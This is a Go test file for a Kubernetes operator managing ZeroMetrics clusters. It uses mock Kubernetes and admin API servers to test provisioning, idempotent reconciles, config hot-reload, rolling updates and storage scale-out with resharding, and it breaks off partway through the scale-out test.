package controller

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/samuelsupe/zerometrics/deploy/operator/internal/api"
	"github.com/samuelsupe/zerometrics/deploy/operator/internal/k8s"
)

// mockK8sServer implements an in-memory HTTP Kubernetes API server supporting
// ZeroMetricsCluster (+ status), StatefulSets, Deployments, Services, ConfigMaps, Pods, and Events.
type mockK8sServer struct {
	mu sync.Mutex

	clusters     map[string]*api.ZeroMetricsCluster
	statefulSets map[string]*api.StatefulSet
	deployments  map[string]*api.Deployment
	services     map[string]*api.Service
	configMaps   map[string]*api.ConfigMap
	pods         map[string][]api.Pod
	events       []api.Event

	autoReadyPods bool

	stsUpdates    int
	deployUpdates int
	cmUpdates     int
	svcUpdates    int

	server *httptest.Server
}

func newMockK8sServer(autoReadyPods bool) *mockK8sServer {
	m := &mockK8sServer{
		clusters:      make(map[string]*api.ZeroMetricsCluster),
		statefulSets:  make(map[string]*api.StatefulSet),
		deployments:   make(map[string]*api.Deployment),
		services:      make(map[string]*api.Service),
		configMaps:    make(map[string]*api.ConfigMap),
		pods:          make(map[string][]api.Pod),
		autoReadyPods: autoReadyPods,
	}
	m.server = httptest.NewServer(http.HandlerFunc(m.handle))
	return m
}

func (m *mockK8sServer) close() { m.server.Close() }

func key(ns, name string) string { return ns + "/" + name }

func (m *mockK8sServer) putCluster(c *api.ZeroMetricsCluster) {
	m.mu.Lock()
	defer m.mu.Unlock()
	clone := deepClone(c)
	m.clusters[key(c.Metadata.Namespace, c.Metadata.Name)] = clone
}

func (m *mockK8sServer) getCluster(ns, name string) *api.ZeroMetricsCluster {
	m.mu.Lock()
	defer m.mu.Unlock()
	if c, ok := m.clusters[key(ns, name)]; ok {
		return deepClone(c)
	}
	return nil
}

func (m *mockK8sServer) getSTS(ns, name string) *api.StatefulSet {
	m.mu.Lock()
	defer m.mu.Unlock()
	if s, ok := m.statefulSets[key(ns, name)]; ok {
		return deepClone(s)
	}
	return nil
}

func (m *mockK8sServer) getDeploy(ns, name string) *api.Deployment {
	m.mu.Lock()
	defer m.mu.Unlock()
	if d, ok := m.deployments[key(ns, name)]; ok {
		return deepClone(d)
	}
	return nil
}

func (m *mockK8sServer) getCM(ns, name string) *api.ConfigMap {
	m.mu.Lock()
	defer m.mu.Unlock()
	if cm, ok := m.configMaps[key(ns, name)]; ok {
		return deepClone(cm)
	}
	return nil
}

func (m *mockK8sServer) getSvc(ns, name string) *api.Service {
	m.mu.Lock()
	defer m.mu.Unlock()
	if svc, ok := m.services[key(ns, name)]; ok {
		return deepClone(svc)
	}
	return nil
}

func (m *mockK8sServer) setAutoReady(v bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	m.autoReadyPods = v
}

func (m *mockK8sServer) markAllStoragePodsReady(ns, clusterName string) {
	m.mu.Lock()
	defer m.mu.Unlock()
	sts := m.statefulSets[key(ns, storageSTSName(clusterName))]
	if sts == nil {
		return
	}
	reps := sts.Spec.ReplicasVal()
	sts.Status.Replicas = reps
	sts.Status.ReadyReplicas = reps
	m.syncPodsLocked(ns, clusterName, "storage", reps, true)
}

func (m *mockK8sServer) syncPodsLocked(ns, clusterName, component string, replicas int32, ready bool) {
	pk := ns + "/" + clusterName + "/" + component
	list := make([]api.Pod, 0, replicas)
	for i := int32(0); i < replicas; i++ {
		phase := "Pending"
		condStatus := "False"
		if ready {
			phase = "Running"
			condStatus = "True"
		}
		list = append(list, api.Pod{
			TypeMeta: api.TypeMeta{APIVersion: "v1", Kind: "Pod"},
			Metadata: api.ObjectMeta{
				Name:      fmt.Sprintf("%s-%s-%d", clusterName, component, i),
				Namespace: ns,
				Labels: map[string]string{
					"app.kubernetes.io/instance":  clusterName,
					"app.kubernetes.io/component": component,
				},
			},
			Status: api.PodStatus{
				Phase: phase,
				PodIP: fmt.Sprintf("10.0.%d.%d", componentOctet(component), i+10),
				Conditions: []api.PodCondition{
					{Type: "Ready", Status: condStatus},
				},
			},
		})
	}
	m.pods[pk] = list
}

func componentOctet(component string) int {
	switch component {
	case "storage":
		return 1
	case "insert":
		return 2
	case "select":
		return 3
	case "agent":
		return 4
	default:
		return 5
	}
}

func (m *mockK8sServer) handle(w http.ResponseWriter, r *http.Request) {
	m.mu.Lock()
	defer m.mu.Unlock()

	path := r.URL.Path
	parts := strings.Split(strings.Trim(path, "/"), "/")

	// /apis/zerometrics.io/v1alpha1/namespaces/{ns}/zerometricsclusters/{name}[/status]
	if len(parts) >= 6 && parts[0] == "apis" && parts[1] == api.Group && parts[2] == api.Version && parts[3] == "namespaces" && parts[5] == api.Resource {
		ns := parts[4]
		if len(parts) == 6 && r.Method == http.MethodGet {
			list := api.ZeroMetricsClusterList{TypeMeta: api.TypeMeta{APIVersion: api.APIVersion, Kind: api.ListKind}}
			for _, c := range m.clusters {
				if c.Metadata.Namespace == ns {
					list.Items = append(list.Items, *deepClone(c))
				}
			}
			writeJSON(w, http.StatusOK, list)
			return
		}
		if len(parts) == 7 {
			name := parts[6]
			c, ok := m.clusters[key(ns, name)]
			if !ok {
				writeNotFound(w, name)
				return
			}
			if r.Method == http.MethodGet {
				writeJSON(w, http.StatusOK, c)
				return
			}
		}
		if len(parts) == 8 && parts[7] == "status" && r.Method == http.MethodPut {
			name := parts[6]
			existing, ok := m.clusters[key(ns, name)]
			if !ok {
				writeNotFound(w, name)
				return
			}
			var incoming api.ZeroMetricsCluster
			if err := json.NewDecoder(r.Body).Decode(&incoming); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			existing.Status = incoming.Status
			writeJSON(w, http.StatusOK, existing)
			return
		}
	}

	// /apis/apps/v1/namespaces/{ns}/statefulsets[/{name}]
	if len(parts) >= 6 && parts[0] == "apis" && parts[1] == "apps" && parts[2] == "v1" && parts[3] == "namespaces" && parts[5] == "statefulsets" {
		ns := parts[4]
		if len(parts) == 6 && r.Method == http.MethodPost {
			var sts api.StatefulSet
			if err := json.NewDecoder(r.Body).Decode(&sts); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			sts.Metadata.ResourceVersion = "1"
			reps := sts.Spec.ReplicasVal()
			sts.Status.Replicas = reps
			if m.autoReadyPods {
				sts.Status.ReadyReplicas = reps
			}
			m.statefulSets[key(ns, sts.Metadata.Name)] = deepClone(&sts)
			inst := sts.Metadata.Labels["app.kubernetes.io/instance"]
			comp := sts.Metadata.Labels["app.kubernetes.io/component"]
			if comp == "" {
				comp = "storage"
			}
			m.syncPodsLocked(ns, inst, comp, reps, m.autoReadyPods)
			writeJSON(w, http.StatusCreated, m.statefulSets[key(ns, sts.Metadata.Name)])
			return
		}
		if len(parts) == 7 {
			name := parts[6]
			existing, ok := m.statefulSets[key(ns, name)]
			switch r.Method {
			case http.MethodGet:
				if !ok {
					writeNotFound(w, name)
					return
				}
				writeJSON(w, http.StatusOK, existing)
				return
			case http.MethodPut:
				if !ok {
					writeNotFound(w, name)
					return
				}
				var sts api.StatefulSet
				if err := json.NewDecoder(r.Body).Decode(&sts); err != nil {
					http.Error(w, err.Error(), http.StatusBadRequest)
					return
				}
				m.stsUpdates++
				prevReady := existing.Status.ReadyReplicas
				newReps := sts.Spec.ReplicasVal()
				sts.Metadata.ResourceVersion = fmt.Sprintf("%d", m.stsUpdates+1)
				sts.Status.Replicas = newReps
				if m.autoReadyPods {
					sts.Status.ReadyReplicas = newReps
				} else {
					if prevReady > newReps {
						sts.Status.ReadyReplicas = newReps
					} else {
						sts.Status.ReadyReplicas = prevReady
					}
				}
				m.statefulSets[key(ns, name)] = deepClone(&sts)
				inst := sts.Metadata.Labels["app.kubernetes.io/instance"]
				comp := sts.Metadata.Labels["app.kubernetes.io/component"]
				if comp == "" {
					comp = "storage"
				}
				if m.autoReadyPods {
					m.syncPodsLocked(ns, inst, comp, newReps, true)
				} else {
					// Preserve previously ready pods and add new pods as Pending.
					pk := ns + "/" + inst + "/" + comp
					updatedPods := make([]api.Pod, 0, newReps)
					for i := int32(0); i < newReps; i++ {
						isReady := i < prevReady
						phase, cond := "Pending", "False"
						if isReady {
							phase, cond = "Running", "True"
						}
						updatedPods = append(updatedPods, api.Pod{
							TypeMeta: api.TypeMeta{APIVersion: "v1", Kind: "Pod"},
							Metadata: api.ObjectMeta{
								Name:      fmt.Sprintf("%s-%s-%d", inst, comp, i),
								Namespace: ns,
								Labels: map[string]string{
									"app.kubernetes.io/instance":  inst,
									"app.kubernetes.io/component": comp,
								},
							},
							Status: api.PodStatus{
								Phase:      phase,
								PodIP:      fmt.Sprintf("10.0.%d.%d", componentOctet(comp), i+10),
								Conditions: []api.PodCondition{{Type: "Ready", Status: cond}},
							},
						})
					}
					m.pods[pk] = updatedPods
				}
				writeJSON(w, http.StatusOK, m.statefulSets[key(ns, name)])
				return
			}
		}
	}

	// /apis/apps/v1/namespaces/{ns}/deployments[/{name}]
	if len(parts) >= 6 && parts[0] == "apis" && parts[1] == "apps" && parts[2] == "v1" && parts[3] == "namespaces" && parts[5] == "deployments" {
		ns := parts[4]
		if len(parts) == 6 && r.Method == http.MethodPost {
			var dep api.Deployment
			if err := json.NewDecoder(r.Body).Decode(&dep); err != nil {
				http.Error(w, err.Error(), http.StatusBadRequest)
				return
			}
			dep.Metadata.ResourceVersion = "1"
			reps := dep.Spec.ReplicasVal()
			dep.Status.Replicas = reps
			if m.autoReadyPods {
				dep.Status.ReadyReplicas = reps
			}
			m.deployments[key(ns, dep.Metadata.Name)] = deepClone(&dep)
			inst := dep.Metadata.Labels["app.kubernetes.io/instance"]
			comp := dep.Metadata.Labels["app.kubernetes.io/component"]
			m.syncPodsLocked(ns, inst, comp, reps, m.autoReadyPods)
			writeJSON(w, http.StatusCreated, m.deployments[key(ns, dep.Metadata.Name)])
			return
		}
		if len(parts) == 7 {
			name := parts[6]
			existing, ok := m.deployments[key(ns, name)]
			switch r.Method {
			case http.MethodGet:
				if !ok {
					writeNotFound(w, name)
					return
				}
				writeJSON(w, http.StatusOK, existing)
				return
			case http.MethodPut:
				if !ok {
					writeNotFound(w, name)
					return
				}
				var dep api.Deployment
				if err := json.NewDecoder(r.Body).Decode(&dep); err != nil {
					http.Error(w, err.Error(), http.StatusBadRequest)
					return
				}
				m.deployUpdates++
				dep.Metadata.ResourceVersion = fmt.Sprintf("%d", m.deployUpdates+1)
				reps := dep.Spec.ReplicasVal()
				dep.Status.Replicas = reps
				if m.autoReadyPods {
					dep.Status.ReadyReplicas = reps
				} else {
					dep.Status.ReadyReplicas = existing.Status.ReadyReplicas
				}
				m.deployments[key(ns, name)] = deepClone(&dep)
				inst := dep.Metadata.Labels["app.kubernetes.io/instance"]
				comp := dep.Metadata.Labels["app.kubernetes.io/component"]
				m.syncPodsLocked(ns, inst, comp, reps, m.autoReadyPods)
				writeJSON(w, http.StatusOK, m.deployments[key(ns, name)])
				return
			}
		}
	}

	// /api/v1/namespaces/{ns}/services|configmaps|pods|events
	if len(parts) >= 5 && parts[0] == "api" && parts[1] == "v1" && parts[2] == "namespaces" {
		ns := parts[3]
		res := parts[4]
		switch res {
		case "services":
			if len(parts) == 5 && r.Method == http.MethodPost {
				var svc api.Service
				if err := json.NewDecoder(r.Body).Decode(&svc); err != nil {
					http.Error(w, err.Error(), http.StatusBadRequest)
					return
				}
				svc.Metadata.ResourceVersion = "1"
				if svc.Spec.ClusterIP == "" {
					svc.Spec.ClusterIP = "10.96.10.20"
				}
				m.services[key(ns, svc.Metadata.Name)] = deepClone(&svc)
				writeJSON(w, http.StatusCreated, m.services[key(ns, svc.Metadata.Name)])
				return
			}
			if len(parts) == 6 {
				name := parts[5]
				existing, ok := m.services[key(ns, name)]
				switch r.Method {
				case http.MethodGet:
					if !ok {
						writeNotFound(w, name)
						return
					}
					writeJSON(w, http.StatusOK, existing)
					return
				case http.MethodPut:
					if !ok {
						writeNotFound(w, name)
						return
					}
					var svc api.Service
					if err := json.NewDecoder(r.Body).Decode(&svc); err != nil {
						http.Error(w, err.Error(), http.StatusBadRequest)
						return
					}
					m.svcUpdates++
					svc.Metadata.ResourceVersion = fmt.Sprintf("%d", m.svcUpdates+1)
					m.services[key(ns, name)] = deepClone(&svc)
					writeJSON(w, http.StatusOK, m.services[key(ns, name)])
					return
				}
			}
		case "configmaps":
			if len(parts) == 5 && r.Method == http.MethodPost {
				var cm api.ConfigMap
				if err := json.NewDecoder(r.Body).Decode(&cm); err != nil {
					http.Error(w, err.Error(), http.StatusBadRequest)
					return
				}
				cm.Metadata.ResourceVersion = "1"
				m.configMaps[key(ns, cm.Metadata.Name)] = deepClone(&cm)
				writeJSON(w, http.StatusCreated, m.configMaps[key(ns, cm.Metadata.Name)])
				return
			}
			if len(parts) == 6 {
				name := parts[5]
				existing, ok := m.configMaps[key(ns, name)]
				switch r.Method {
				case http.MethodGet:
					if !ok {
						writeNotFound(w, name)
						return
					}
					writeJSON(w, http.StatusOK, existing)
					return
				case http.MethodPut:
					if !ok {
						writeNotFound(w, name)
						return
					}
					var cm api.ConfigMap
					if err := json.NewDecoder(r.Body).Decode(&cm); err != nil {
						http.Error(w, err.Error(), http.StatusBadRequest)
						return
					}
					m.cmUpdates++
					cm.Metadata.ResourceVersion = fmt.Sprintf("%d", m.cmUpdates+1)
					m.configMaps[key(ns, name)] = deepClone(&cm)
					writeJSON(w, http.StatusOK, m.configMaps[key(ns, name)])
					return
				}
			}
		case "pods":
			if len(parts) == 5 && r.Method == http.MethodGet {
				sel := parseLabelSelector(r.URL.Query().Get("labelSelector"))
				var items []api.Pod
				for _, group := range m.pods {
					for _, pod := range group {
						if pod.Metadata.Namespace == ns && labelsMatch(pod.Metadata.Labels, sel) {
							items = append(items, pod)
						}
					}
				}
				writeJSON(w, http.StatusOK, api.PodList{
					TypeMeta: api.TypeMeta{APIVersion: "v1", Kind: "PodList"},
					Items:    items,
				})
				return
			}
		case "events":
			if len(parts) == 5 && r.Method == http.MethodPost {
				var ev api.Event
				if err := json.NewDecoder(r.Body).Decode(&ev); err != nil {
					http.Error(w, err.Error(), http.StatusBadRequest)
					return
				}
				m.events = append(m.events, ev)
				writeJSON(w, http.StatusCreated, ev)
				return
			}
		}
	}

	http.Error(w, "unhandled mock k8s route: "+r.Method+" "+path, http.StatusNotFound)
}

func parseLabelSelector(raw string) map[string]string {
	out := map[string]string{}
	if strings.TrimSpace(raw) == "" {
		return out
	}
	for _, pair := range strings.Split(raw, ",") {
		kv := strings.SplitN(strings.TrimSpace(pair), "=", 2)
		if len(kv) == 2 {
			out[strings.TrimSpace(kv[0])] = strings.TrimSpace(kv[1])
		}
	}
	return out
}

func labelsMatch(labels, sel map[string]string) bool {
	for k, v := range sel {
		if labels[k] != v {
			return false
		}
	}
	return true
}

func writeJSON(w http.ResponseWriter, code int, v any) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(code)
	_ = json.NewEncoder(w).Encode(v)
}

func writeNotFound(w http.ResponseWriter, name string) {
	writeJSON(w, http.StatusNotFound, api.K8sStatus{
		Status:  "Failure",
		Reason:  "NotFound",
		Message: fmt.Sprintf("resource %q not found", name),
		Code:    http.StatusNotFound,
	})
}

func deepClone[T any](v *T) *T {
	b, err := json.Marshal(v)
	if err != nil {
		panic(err)
	}
	var out T
	if err := json.Unmarshal(b, &out); err != nil {
		panic(err)
	}
	return &out
}

// mockZeroMetricsServer simulates ZeroMetrics admin scale, cluster status, and per-pod /-/reload endpoints.
type mockZeroMetricsServer struct {
	mu sync.Mutex

	scaleRequests []ScaleRequest
	reloadedPods  []string
	reshardQueue  []ClusterReshardInfo
	statusCalls   int
	reloadErr     string

	server *httptest.Server
}

func newMockZeroMetricsServer() *mockZeroMetricsServer {
	z := &mockZeroMetricsServer{
		reshardQueue: []ClusterReshardInfo{{Phase: "completed", OperationID: "op-default"}},
	}
	z.server = httptest.NewServer(http.HandlerFunc(z.handle))
	return z
}

func (z *mockZeroMetricsServer) close() { z.server.Close() }

func (z *mockZeroMetricsServer) setReshardSequence(seq ...ClusterReshardInfo) {
	z.mu.Lock()
	defer z.mu.Unlock()
	z.reshardQueue = append([]ClusterReshardInfo(nil), seq...)
}

func (z *mockZeroMetricsServer) handle(w http.ResponseWriter, r *http.Request) {
	z.mu.Lock()
	defer z.mu.Unlock()

	switch {
	case r.Method == http.MethodPost && r.URL.Path == "/api/v1/admin/cluster/scale":
		var req ScaleRequest
		if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
			http.Error(w, err.Error(), http.StatusBadRequest)
			return
		}
		z.scaleRequests = append(z.scaleRequests, req)
		writeJSON(w, http.StatusAccepted, ScaleResponse{
			OperationID: fmt.Sprintf("op-%d", len(z.scaleRequests)),
			Phase:       "migrating",
		})
		return
	case r.Method == http.MethodGet && r.URL.Path == "/api/v1/status/cluster":
		z.statusCalls++
		info := ClusterReshardInfo{Phase: "idle"}
		if len(z.reshardQueue) > 0 {
			info = z.reshardQueue[0]
			if len(z.reshardQueue) > 1 {
				z.reshardQueue = z.reshardQueue[1:]
			}
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"status": "success",
			"data": map[string]any{
				"reshard": info,
			},
		})
		return
	case r.Method == http.MethodPost && strings.HasPrefix(r.URL.Path, "/pods/"):
		if z.reloadErr != "" {
			http.Error(w, z.reloadErr, http.StatusInternalServerError)
			return
		}
		podName := strings.TrimPrefix(r.URL.Path, "/pods/")
		z.reloadedPods = append(z.reloadedPods, podName)
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("reloaded\n"))
		return
	default:
		http.Error(w, "unexpected route "+r.Method+" "+r.URL.Path, http.StatusNotFound)
	}
}

func makeSampleCluster(ns, name string, storageReplicas int32) *api.ZeroMetricsCluster {
	return &api.ZeroMetricsCluster{
		TypeMeta: api.TypeMeta{APIVersion: api.APIVersion, Kind: api.Kind},
		Metadata: api.ObjectMeta{
			Name:       name,
			Namespace:  ns,
			UID:        "uid-prod-1234",
			Generation: 1,
		},
		Spec: api.ZeroMetricsClusterSpec{
			Image:   "ghcr.io/samuelsupe/zerometrics",
			Version: "0.8.0",
			Storage: api.StorageSpec{
				Replicas:         api.Int32Ptr(storageReplicas),
				StorageClassName: "gp3",
				VolumeSize:       "200Gi",
				Zones:            []string{"us-east-1a", "us-east-1b", "us-east-1c"},
				Resources: api.ResourceRequirements{
					Requests: map[string]string{"cpu": "1", "memory": "4Gi"},
					Limits:   map[string]string{"cpu": "4", "memory": "8Gi"},
				},
			},
			Insert:            api.WorkloadSpec{Replicas: api.Int32Ptr(2)},
			Select:            api.WorkloadSpec{Replicas: api.Int32Ptr(2)},
			ReplicationFactor: api.Int32Ptr(3),
			WriteMode:         "quorum",
			Discovery: api.DiscoverySpec{
				Mode:           "dns_srv",
				PollIntervalMs: 5000,
				LeaseTtlMs:     30000,
			},
			Autoscale: api.AutoscaleSpec{
				Enabled:                 api.BoolPtr(true),
				AutoReshard:             api.BoolPtr(true),
				DrainBeforeShrink:       api.BoolPtr(true),
				RebalanceTimeoutSeconds: 600,
			},
			Exemplars: api.ExemplarsSpec{
				Mode:       "store",
				MaxEntries: api.Int64Ptr(100000),
				Retention:  "2h",
			},
			CardinalityLimits: &api.CardinalityLimitsSpec{
				MaxSeriesPerMetric:     50000,
				MaxValuesPerLabel:      25000,
				MaxLabelNamesPerSeries: 64,
				MaxLabelValueLen:       512,
				MetricLimits: map[string]int64{
					"http_requests_total": 200000,
				},
			},
			ObjectStorage: &api.ObjectStorageSpec{
				Service:            "s3",
				Bucket:             "acme-zm-cold",
				Region:             "us-east-1",
				Root:               "prod",
				CredentialMode:     "ambient",
				ServiceAccountName: "zerometrics-s3-irsa",
			},
			Auth: &api.AuthSpec{
				Mode:     "oidc",
				Issuer:   "https://sso.example.com",
				Audience: "zerometrics",
				JWKSURL:  "https://sso.example.com/jwks",
				RBACRoles: map[string]api.RBACRoleSpec{
					"payments-reader": {
						Actions:        []string{"read"},
						LabelSelectors: []string{`namespace="payments"`},
					},
				},
			},
			HotReload: api.HotReloadSpec{
				Enabled:      api.BoolPtr(true),
				EndpointPath: "/-/reload",
			},
		},
	}
}

func newTestHarness(t *testing.T, autoReadyPods bool) (*mockK8sServer, *mockZeroMetricsServer, *Reconciler) {
	t.Helper()
	mk := newMockK8sServer(autoReadyPods)
	zm := newMockZeroMetricsServer()
	t.Cleanup(func() {
		mk.close()
		zm.close()
	})

	client, err := k8s.NewClient(k8s.Config{BaseURL: mk.server.URL})
	if err != nil {
		t.Fatalf("create k8s client: %v", err)
	}
	metrics := NewMetrics()
	rec := NewReconciler(client, metrics, slog.New(slog.NewTextHandler(io.Discard, nil)))
	rec.ReshardPollInterval = 5 * time.Millisecond
	rec.MaxReshardPolls = 1
	rec.AdminEndpointFunc = func(*api.ZeroMetricsCluster) string { return zm.server.URL }
	rec.PodReloadURLFunc = func(_ *api.ZeroMetricsCluster, pod api.Pod, endpointPath string) string {
		return zm.server.URL + "/pods/" + pod.Metadata.Name + endpointPath
	}
	return mk, zm, rec
}

func TestReconcile_InitialProvisioningAndIdempotency(t *testing.T) {
	mk, _, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile failed: %v", err)
	}

	// Verify Headless + Insert + Select Services.
	headless := mk.getSvc("obs", "prod-storage-headless")
	if headless == nil || headless.Spec.ClusterIP != "None" || !headless.Spec.PublishNotReadyAddresses {
		t.Fatalf("expected headless storage service, got %+v", headless)
	}
	if mk.getSvc("obs", "prod-insert") == nil || mk.getSvc("obs", "prod-select") == nil {
		t.Fatalf("expected insert and select client services to be created")
	}

	// Verify ConfigMap content & SHA-256 annotation.
	cm := mk.getCM("obs", "prod-config")
	if cm == nil {
		t.Fatal("expected ConfigMap prod-config")
	}
	cfgHash := cm.Metadata.Annotations[api.AnnotationConfigHash]
	if len(cfgHash) != 64 {
		t.Fatalf("expected 64-hex SHA-256 configHash, got %q", cfgHash)
	}
	yamlBody := cm.Data[configMapFileKey]
	for _, needle := range []string{
		"mode: dns_srv",
		"prod-storage-headless.obs.svc.cluster.local:9400",
		"mode: store",
		"max_series_per_metric: 50000",
		"credential_mode: ambient",
		"mode: oidc",
		"payments-reader",
	} {
		if !strings.Contains(yamlBody, needle) {
			t.Fatalf("rendered ConfigMap missing %q:\n%s", needle, yamlBody)
		}
	}

	// Verify Storage StatefulSet, Insert Deployment, Select Deployment.
	sts := mk.getSTS("obs", "prod-storage")
	if sts == nil || sts.Spec.ReplicasVal() != 3 || sts.Spec.ServiceName != "prod-storage-headless" {
		t.Fatalf("unexpected storage StatefulSet: %+v", sts)
	}
	if sts.Spec.Template.Spec.ServiceAccountName != "zerometrics-s3-irsa" {
		t.Fatalf("expected IRSA serviceAccountName on StatefulSet, got %q", sts.Spec.Template.Spec.ServiceAccountName)
	}
	if len(sts.Spec.VolumeClaimTemplates) != 1 || sts.Spec.VolumeClaimTemplates[0].Spec.Resources.Requests["storage"] != "200Gi" {
		t.Fatalf("unexpected VolumeClaimTemplates: %+v", sts.Spec.VolumeClaimTemplates)
	}
	if dep := mk.getDeploy("obs", "prod-insert"); dep == nil || dep.Spec.ReplicasVal() != 2 {
		t.Fatalf("unexpected insert Deployment: %+v", dep)
	}
	if dep := mk.getDeploy("obs", "prod-select"); dep == nil || dep.Spec.ReplicasVal() != 2 {
		t.Fatalf("unexpected select Deployment: %+v", dep)
	}

	// Verify CRD Status updated to Ready.
	updated := mk.getCluster("obs", "prod")
	if updated.Status.Phase != api.PhaseReady {
		t.Fatalf("expected status.phase=Ready, got %q", updated.Status.Phase)
	}
	if updated.Status.ReadyStorageReplicas != 3 || updated.Status.ReadyInsertReplicas != 2 || updated.Status.ReadySelectReplicas != 2 {
		t.Fatalf("unexpected ready replica counts: %+v", updated.Status)
	}
	if updated.Status.ConfigHash != cfgHash {
		t.Fatalf("expected status.configHash=%q, got %q", cfgHash, updated.Status.ConfigHash)
	}

	// Second reconcile must be a clean no-op with zero workload updates.
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("idempotent reconcile failed: %v", err)
	}
	if mk.stsUpdates != 0 || mk.deployUpdates != 0 || mk.cmUpdates != 0 || mk.svcUpdates != 0 {
		t.Fatalf("expected 0 updates on steady-state reconcile, got sts=%d deploy=%d cm=%d svc=%d",
			mk.stsUpdates, mk.deployUpdates, mk.cmUpdates, mk.svcUpdates)
	}
}

func TestReconcile_ConfigChangeTriggersHotReloadWithoutRestart(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile failed: %v", err)
	}
	initialHash := mk.getCluster("obs", "prod").Status.ConfigHash

	// Mutate runtime config (exemplars + cardinality limits) on running cluster.
	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Exemplars.MaxEntries = api.Int64Ptr(500000)
	c.Spec.CardinalityLimits.MaxSeriesPerMetric = 120000
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("hot-reload reconcile failed: %v", err)
	}

	// ConfigMap MUST be updated with a new hash, while StatefulSet & Deployments MUST NOT be updated (0 restarts).
	if mk.cmUpdates != 1 {
		t.Fatalf("expected ConfigMap to be updated once, got %d", mk.cmUpdates)
	}
	if mk.stsUpdates != 0 || mk.deployUpdates != 0 {
		t.Fatalf("expected ZERO StatefulSet/Deployment updates on hot-reload, got sts=%d deploy=%d", mk.stsUpdates, mk.deployUpdates)
	}

	// Verify POST /-/reload hit all 7 running pods (3 storage + 2 insert + 2 select).
	zm.mu.Lock()
	reloaded := append([]string(nil), zm.reloadedPods...)
	zm.mu.Unlock()
	if len(reloaded) != 7 {
		t.Fatalf("expected 7 pods hot-reloaded, got %d: %v", len(reloaded), reloaded)
	}
	for _, r := range reloaded {
		if !strings.HasSuffix(r, "/-/reload") {
			t.Fatalf("expected reload path suffix /-/reload, got %q", r)
		}
	}

	updated := mk.getCluster("obs", "prod")
	if updated.Status.Phase != api.PhaseReady {
		t.Fatalf("expected Ready after hot-reload, got %q", updated.Status.Phase)
	}
	if updated.Status.ConfigHash == initialHash {
		t.Fatalf("expected status.configHash to change after hot-reload")
	}
	if rec.Metrics.HotReloadsTotal() != 1 {
		t.Fatalf("expected zm_operator_hot_reloads_total=1, got %d", rec.Metrics.HotReloadsTotal())
	}
}

func TestReconcile_HotReloadDisabledTriggersRollingUpdate(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	cluster.Spec.HotReload.Enabled = api.BoolPtr(false)
	mk.putCluster(cluster)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile failed: %v", err)
	}
	c := mk.getCluster("obs", "prod")
	c.Spec.Exemplars.Mode = "drop"
	mk.putCluster(c)

	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("reconcile with hotReload=false failed: %v", err)
	}
	if mk.stsUpdates != 1 || mk.deployUpdates != 2 {
		t.Fatalf("expected rolling update on sts & both deployments when hotReload=false, got sts=%d deploy=%d", mk.stsUpdates, mk.deployUpdates)
	}
	zm.mu.Lock()
	reloadedCount := len(zm.reloadedPods)
	zm.mu.Unlock()
	if reloadedCount != 0 {
		t.Fatalf("expected 0 HTTP hot-reloads when hotReload=false, got %d", reloadedCount)
	}
}

func TestReconcile_ScaleOut_3To4_GrowsStatefulSetTriggersAddAndWaitsReshard(t *testing.T) {
	mk, zm, rec := newTestHarness(t, true)
	cluster := makeSampleCluster("obs", "prod", 3)
	mk.putCluster(cluster)

	// Step 0: Provision healthy 3-node cluster.
	if _, err := rec.Reconcile(context.Background(), "obs", "prod"); err != nil {
		t.Fatalf("initial reconcile failed: %v", err)
	}

	// Step 1: Request scale-out 3 -> 4 while pod-3 is NOT yet Ready.
	mk.setAutoReady(false)
	c := mk.getCluster("obs", "prod")
	c.Metadata.Generation = 2
	c.Spec.Storage.Replicas = api.Int32Ptr(4)
	mk.putCluster(c)

	res, err := rec.Reconcile(context.Background(), "obs", "prod")
	if err != nil {
		t.Fatalf("scale-out step 1 failed: %v", err)
	}
	if res.RequeueAfter == 0 {
		t.Fatalf("expected requeue while waiting for pod-3 readiness")
	}
	if sts := mk.getSTS("obs", "prod-storage"); sts.Spec.ReplicasVal() != 4 {
		t.Fatalf("expected StatefulSet grown to 4 immediately on scale-out, got %d", sts.Spec.ReplicasVal())
	}
	if st := mk.getCluster("obs", "prod").Status; st.Phase != api.PhaseScaling {
		t.Fatalf("expected status.phase=Scaling while pod-3 pending, got %q", st.Phase)
	}
	zm.mu.Lock()
	if len(zm.scaleRequests) != 0 {
		zm.mu.Unlock()
		t.Fatalf("must NOT call scale add before new pod-3 is Ready!")
	}
	zm.mu.Unlock()

	// Step 2: Pod-3 becomes Ready; ZeroMetrics reports migrating first, then completed.
	mk.markAllStoragePodsReady("obs", "prod")
	zm.setReshardSequence(
		ClusterReshardInfo{Phase: "migrating", OperationID: "op-1", TotalSlotMoves: 16, CompletedSlotMoves: 6, BytesMigrated: 1024},
		ClusterReshardInfo{Phase: "completed", OperationID: "op-1", TotalSlotMoves: 16, CompletedSlotMoves: 16, BytesMigrated: 4096},
	)

	res, err = rec.Reconcile(context.Background(), "obs", "prod")
	if err != nil {
		t.Fatalf("scale-out step 2 failed: %v", err)
	}
	if res.RequeueAfter == 0 {
		t.Fatalf("expected requeue while reshard is migrating")
	}
